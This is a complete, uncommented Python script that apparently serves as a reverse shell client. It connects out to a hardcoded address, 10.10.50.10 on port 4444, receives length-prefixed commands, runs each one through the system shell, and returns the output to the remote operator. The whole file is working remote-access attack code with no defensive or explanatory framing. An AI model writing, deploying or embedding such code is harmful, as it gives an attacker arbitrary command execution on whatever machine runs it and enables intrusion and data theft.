from __future__ import annotations

import socket
import struct
import subprocess

SERVER_IP = "10.10.50.10"
SERVER_PORT = 4444


def recv_exact(sock: socket.socket, n: int) -> bytes | None:
    buf = bytearray()
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            return None
        buf.extend(chunk)
    return bytes(buf)


def send_msg(sock: socket.socket, payload: bytes) -> None:
    header = struct.pack("!I", len(payload))
    sock.sendall(header + payload)


def recv_msg(sock: socket.socket) -> bytes | None:
    header = recv_exact(sock, 4)
    if header is None:
        return None
    (msg_len,) = struct.unpack("!I", header)
    return recv_exact(sock, msg_len)


def main() -> None:
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((SERVER_IP, SERVER_PORT))
    try:
        while True:
            raw_cmd = recv_msg(s)
            if raw_cmd is None:
                break
            cmd = raw_cmd.decode("utf-8", errors="replace").strip()
            if cmd.lower() == "exit":
                break
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
            output = result.stdout + result.stderr
            if not output:
                output = "[no output]\n"
            send_msg(s, output.encode("utf-8"))
    finally:
        s.close()


if __name__ == "__main__":
    main()
